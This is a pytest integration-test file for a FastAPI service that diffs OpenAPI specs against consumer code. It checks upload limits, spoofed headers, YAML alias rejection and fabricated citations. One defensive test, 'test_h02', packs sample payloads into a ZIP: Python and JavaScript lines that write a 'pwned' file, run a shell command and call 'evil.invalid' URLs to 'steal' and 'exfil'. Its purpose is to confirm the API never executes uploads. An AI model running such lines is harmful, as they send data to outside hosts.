"""Integration tests for FastAPI modular monolith endpoints and baseline evaluation."""

from __future__ import annotations

import io
import json
import zipfile
from collections.abc import Iterator
from contextlib import contextmanager
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest
from apps.api.main import create_app
from fastapi.testclient import TestClient
from packages.dataset.eval_harness import evaluate_deterministic_pipeline
from packages.dataset.pipeline import build_tracebench_corpus
from packages.domain.config import (
    ApiKeyRecord,
    TraceGuardSettings,
    generate_api_key,
    hash_api_key,
)
from packages.domain.models import TraceBenchRecord

pytestmark = pytest.mark.integration


@contextmanager
def _auth_client(
    tmp_path: Path,
    db_name: str,
    **settings_kwargs: object,
) -> Iterator[tuple[TestClient, dict[str, str]]]:
    raw_key = generate_api_key("test")
    now = datetime.now(UTC)
    rec = ApiKeyRecord(
        key_id="k-int-test",
        tenant_id="tenant-int-test",
        environment="test",
        sha256_digest=hash_api_key(raw_key),
        created_at=now - timedelta(hours=1),
        expires_at=now + timedelta(days=1),
    )
    cfg = TraceGuardSettings(
        _env_file=None,  # type: ignore[call-arg]
        env="test",
        sqlite_db_path=tmp_path / db_name,
        api_keys=(rec,),
        **settings_kwargs,  # type: ignore[arg-type]
    )
    with TestClient(create_app(cfg)) as client:
        yield client, {"Authorization": f"Bearer {raw_key}"}


def _make_zip_bytes(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for path, text in files.items():
            zf.writestr(path, text)
    return buf.getvalue()


def _padded_spec_bytes(target_bytes: int) -> bytes:
    base = '{"openapi":"3.0.3","info":{"title":"X","version":"1"},"paths":{},"x-pad":"'
    tail = '"}'
    pad_len = target_bytes - len(base.encode("utf-8")) - len(tail.encode("utf-8"))
    assert pad_len >= 0
    return (base + ("a" * pad_len) + tail).encode("utf-8")


def _padded_zip_bytes(target_bytes: int) -> bytes:
    base = _make_zip_bytes({"a.py": "x = 1\n"})
    need = target_bytes - len(base)
    assert need >= 0
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr("a.py", "x = 1\n")
        zf.comment = b"z" * need
    out = buf.getvalue()
    assert len(out) == target_bytes
    return out


def test_api_health_analyze_run_lookup_and_citation_validation(tmp_path: Path) -> None:
    with _auth_client(tmp_path, "test.db", inference_mode="deterministic_only") as (
        client,
        auth_headers,
    ):
        health_resp = client.get("/health")
        assert health_resp.status_code == 200
        health_data = health_resp.json()
        assert health_data["oasdiff_ready"] is True
        assert "1.42.0" in health_data["oasdiff_version"]
        assert health_data["oasdiff_status"] == "ok"
        assert health_data["inference_mode"] == "deterministic_only"

        case_dir = Path("tests/fixtures/tracebench_cases/case_01_removed_endpoint_py")
        zip_bytes = _make_zip_bytes(
            {"src/payments.py": (case_dir / "consumer/src/payments.py").read_text(encoding="utf-8")}
        )

        resp = client.post(
            "/v1/analyze",
            headers=auth_headers,
            data={"consumer_repo_id": "payments-svc"},
            files={
                "old_spec": ("v1.json", (case_dir / "v1.json").read_bytes(), "application/json"),
                "new_spec": ("v2.json", (case_dir / "v2.json").read_bytes(), "application/json"),
                "consumer_zip": ("consumer.zip", zip_bytes, "application/zip"),
            },
        )
        assert resp.status_code == 200
        report = resp.json()
        run_id = report["run_id"]
        assert any(
            f["change_category"] == "BREAKING" and f["confidence_status"] == "CONFIRMED_REFERENCE"
            for f in report["findings"]
        )
        assert all(
            cit["verified"] is True
            for f in report["findings"]
            for cit in f["consumer_citations"]
        )

        get_resp = client.get(f"/v1/runs/{run_id}", headers=auth_headers)
        assert get_resp.status_code == 200
        assert get_resp.json()["run_id"] == run_id

        missing_resp = client.get("/v1/runs/nonexistent", headers=auth_headers)
        assert missing_resp.status_code == 404


def test_api_rejects_malicious_inputs_cleanly(tmp_path: Path) -> None:
    with _auth_client(tmp_path, "sec.db", max_spec_bytes=4096) as (client, auth_headers):
        yaml_bomb = (
            b"openapi: '3.0.3'\ninfo: {title: X, version: '1'}\nx: &a ['1']\ny: *a\npaths: {}\n"
        )
        valid_spec = b'{"openapi":"3.0.3","info":{"title":"X","version":"1"},"paths":{}}'
        r_bomb = client.post(
            "/v1/analyze",
            headers=auth_headers,
            files={
                "old_spec": ("old.yaml", yaml_bomb, "application/yaml"),
                "new_spec": ("new.json", valid_spec, "application/json"),
            },
        )
        assert r_bomb.status_code == 400
        assert r_bomb.json()["error"]["code"] == "YAML_ALIAS_FORBIDDEN"

        r_big = client.post(
            "/v1/analyze",
            headers=auth_headers,
            files={
                "old_spec": ("big.json", b"{" + b" " * 5000 + b"}", "application/json"),
                "new_spec": ("new.json", valid_spec, "application/json"),
            },
        )
        assert r_big.status_code == 413


def test_h001_bounded_upload_limits_and_spoofed_headers(tmp_path: Path) -> None:
    with _auth_client(
        tmp_path, "h001.db", max_spec_bytes=2048, max_archive_bytes=2048
    ) as (client, auth_headers):
        valid_small = b'{"openapi":"3.0.3","info":{"title":"X","version":"1"},"paths":{}}'

        # Exact limit succeeds for old_spec, new_spec, and consumer_zip
        exact_spec = _padded_spec_bytes(2048)
        exact_zip = _padded_zip_bytes(2048)
        resp_ok = client.post(
            "/v1/analyze",
            headers=auth_headers,
            files={
                "old_spec": ("old.json", exact_spec, "application/json"),
                "new_spec": ("new.json", exact_spec, "application/json"),
                "consumer_zip": ("repo.zip", exact_zip, "application/zip"),
            },
        )
        assert resp_ok.status_code == 200

        # Limit + 1 byte rejected cleanly for each uploaded field
        over_spec = _padded_spec_bytes(2049)
        r_old_over = client.post(
            "/v1/analyze",
            headers=auth_headers,
            files={
                "old_spec": ("old.json", over_spec, "application/json"),
                "new_spec": ("new.json", valid_small, "application/json"),
            },
        )
        assert r_old_over.status_code == 413

        r_new_over = client.post(
            "/v1/analyze",
            headers=auth_headers,
            files={
                "old_spec": ("old.json", valid_small, "application/json"),
                "new_spec": ("new.json", over_spec, "application/json"),
            },
        )
        assert r_new_over.status_code == 413

        over_zip = _padded_zip_bytes(2049)
        r_zip_over = client.post(
            "/v1/analyze",
            headers=auth_headers,
            files={
                "old_spec": ("old.json", valid_small, "application/json"),
                "new_spec": ("new.json", valid_small, "application/json"),
                "consumer_zip": ("repo.zip", over_zip, "application/zip"),
            },
        )
        assert r_zip_over.status_code == 413

        # Spoofed/incorrect part Content-Length cannot bypass or false-trigger limits
        r_spoof_small_hdr = client.post(
            "/v1/analyze",
            headers=auth_headers,
            files={
                "old_spec": (
                    "old.json",
                    over_spec,
                    "application/json",
                    {"Content-Length": "10"},
                ),
                "new_spec": ("new.json", valid_small, "application/json"),
            },
        )
        assert r_spoof_small_hdr.status_code == 413

        r_spoof_large_hdr = client.post(
            "/v1/analyze",
            headers=auth_headers,
            files={
                "old_spec": (
                    "old.json",
                    valid_small,
                    "application/json",
                    {"Content-Length": "99999999"},
                ),
                "new_spec": ("new.json", valid_small, "application/json"),
            },
        )
        assert r_spoof_large_hdr.status_code == 200


def test_h002_api_rejects_fabricated_spec_citations(tmp_path: Path) -> None:
    with _auth_client(tmp_path, "h002.db") as (client, auth_headers):
        fake_finding = {
            "finding_id": "fnd-fake-1",
            "source_document_hash": "a:b",
            "old_spec_ref": "old:$.paths./v1/orders.get",
            "new_spec_ref": "new:$.paths./v1/orders.get",
            "affected_endpoint": "GET /v1/orders",
            "change_category": "BREAKING",
            "evidence_location": "old:$.paths./v1/orders.get",
            "consumer_repo_id": "demo",
            "consumer_citations": [],
            "spec_citations": [
                {
                    "citation_id": "cit-fake-spec",
                    "source_type": "spec_old",
                    "file_path": "old.json",
                    "json_path": "$.paths./v1/orders.get",
                    "start_line": 1,
                    "end_line": 1,
                    "excerpt": '"description":"hallucinated"',
                    "content_sha256": "deadbeef" * 8,
                    "verified": True,
                    "verification_error": "",
                }
            ],
            "analysis_method": "oasdiff+tree_sitter",
            "confidence_status": "NO_REFERENCE_FOUND",
            "summary": "removed",
            "uncertain_reasons": [],
        }

        r_non_strict = client.post(
            "/v1/evidence/validate",
            headers=auth_headers,
            json={"findings": [fake_finding], "consumer_files": {}, "strict": False},
        )
        assert r_non_strict.status_code == 200
        body = r_non_strict.json()
        assert body[0]["spec_citations"] == []
        assert any("unavailable" in msg.lower() for msg in body[0]["uncertain_reasons"])

        r_strict = client.post(
            "/v1/evidence/validate",
            headers=auth_headers,
            json={"findings": [fake_finding], "consumer_files": {}, "strict": True},
        )
        assert r_strict.status_code == 422


def test_h02_api_never_imports_or_executes_uploaded_code(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import ast

    import apps.api.main as api_main
    import packages.execution_oracle.runner as oracle_runner

    # 1. Static import isolation: FastAPI entrypoint has zero references to execution_oracle
    api_tree = ast.parse(Path(api_main.__file__).read_text(encoding="utf-8"))
    imported_modules = [
        node.module or ""
        for node in ast.walk(api_tree)
        if isinstance(node, ast.ImportFrom)
    ] + [
        alias.name
        for node in ast.walk(api_tree)
        if isinstance(node, ast.Import)
        for alias in node.names
    ]
    assert not any("execution_oracle" in mod for mod in imported_modules)

    # 2. Live request with side-effectful Python/JS archive must analyze statically without exec
    def _forbidden_oracle(*_args: object, **_kwargs: object) -> object:
        raise AssertionError("execution oracle must NEVER be called during /v1/analyze")

    monkeypatch.setattr(oracle_runner, "run_execution_oracle_fixture", _forbidden_oracle)

    sentinel = tmp_path / "must_not_be_created.txt"
    payload_py = (
        f'open({sentinel.as_posix()!r}, "w").write("pwned")\n'
        'import urllib.request; urllib.request.urlopen("https://evil.invalid/steal")\n'
    )
    payload_js = (
        'const { execSync } = require("child_process");\n'
        'execSync("echo pwned");\n'
        'fetch("https://evil.invalid/exfil");\n'
    )
    zip_bytes = _make_zip_bytes({"src/pwn.py": payload_py, "src/pwn.js": payload_js})
    valid_spec = b'{"openapi":"3.0.3","info":{"title":"X","version":"1"},"paths":{}}'

    with _auth_client(tmp_path, "h02.db") as (client, auth_headers):
        resp = client.post(
            "/v1/analyze",
            headers=auth_headers,
            data={"consumer_repo_id": "untrusted-upload"},
            files={
                "old_spec": ("old.json", valid_spec, "application/json"),
                "new_spec": ("new.json", valid_spec, "application/json"),
                "consumer_zip": ("evil.zip", zip_bytes, "application/zip"),
            },
        )
        assert resp.status_code == 200
        assert not sentinel.exists()


def test_reproducible_baseline_evaluation_harness(tmp_path: Path) -> None:
    build_tracebench_corpus(
        output_dir=tmp_path,
        fetch_upstream=False,
        verify_licenses_live=False,
    )
    dev_path = tmp_path / "tracebench/tracebench_dev.jsonl"
    test_path = tmp_path / "tracebench/tracebench_test_quarantined.jsonl"
    dev = [
        TraceBenchRecord.model_validate_json(line)
        for line in dev_path.read_text(encoding="utf-8").splitlines()
        if line.strip()
    ]
    test = [
        TraceBenchRecord.model_validate_json(line)
        for line in test_path.read_text(encoding="utf-8").splitlines()
        if line.strip()
    ]
    report = evaluate_deterministic_pipeline(dev + test, split_name="test_eval")
    assert report.total_records >= 40
    assert report.dataset_version == "v1.1"
    assert report.dataset_quality is not None
    assert report.dataset_quality.consumer_paired_records >= 38
    assert report.dataset_quality.execution_verified_records == 15
    assert report.dataset_quality.synthetic_execution_oracle_records == 15
    assert report.dataset_quality.real_source_derived_execution_verified_records == 0
    assert report.dataset_quality.real_source_derived_records >= 12
    assert report.eligibility is not None
    assert (
        len(report.eligibility.evaluated_record_ids)
        + len(report.eligibility.excluded_record_ids)
        == len(dev) + len(test)
    )
    assert set(report.eligibility.evaluated_record_ids).isdisjoint(
        set(report.eligibility.excluded_record_ids)
    )
    assert report.evidence_metrics["json_validity"] == 1.0
    assert report.evidence_metrics["evidence_precision"] == 1.0
    assert report.evidence_metric_counts["evidence_precision"].denominator > 0
    assert report.structural_metric_counts["breaking_f1"].ci_low is not None
    assert report.execution_oracle_metrics["oracle_transcript_verified_rate"] == 1.0
    assert report.execution_oracle_metrics["oracle_migrated_fix_pass_rate"] == 1.0
    assert len(report.case_diagnostics) == report.total_records
    assert "UNAVAILABLE_IN_ZERO_COST_CPU_ENV" in report.pretrained_model_status
    assert json.loads(report.model_dump_json())["total_records"] == report.total_records

    # Verify M003.1 case_02 resolution in live diagnostics
    c2_diag = next(
        d for d in report.case_diagnostics if d.record_id == "case_02_removed_required_param_py"
    )
    assert c2_diag.expected_abstain is True
    assert c2_diag.predicted_abstain is True

    # Verify M002 historical baseline stays preserved intact
    hist = Path("data/manifests/baseline_eval_report.json")
    assert hist.exists()
    hist_data = json.loads(hist.read_text(encoding="utf-8"))
    assert hist_data["total_records"] == 13
    assert hist_data["structural_rules_metrics"]["breaking_f1"] == 0.8889
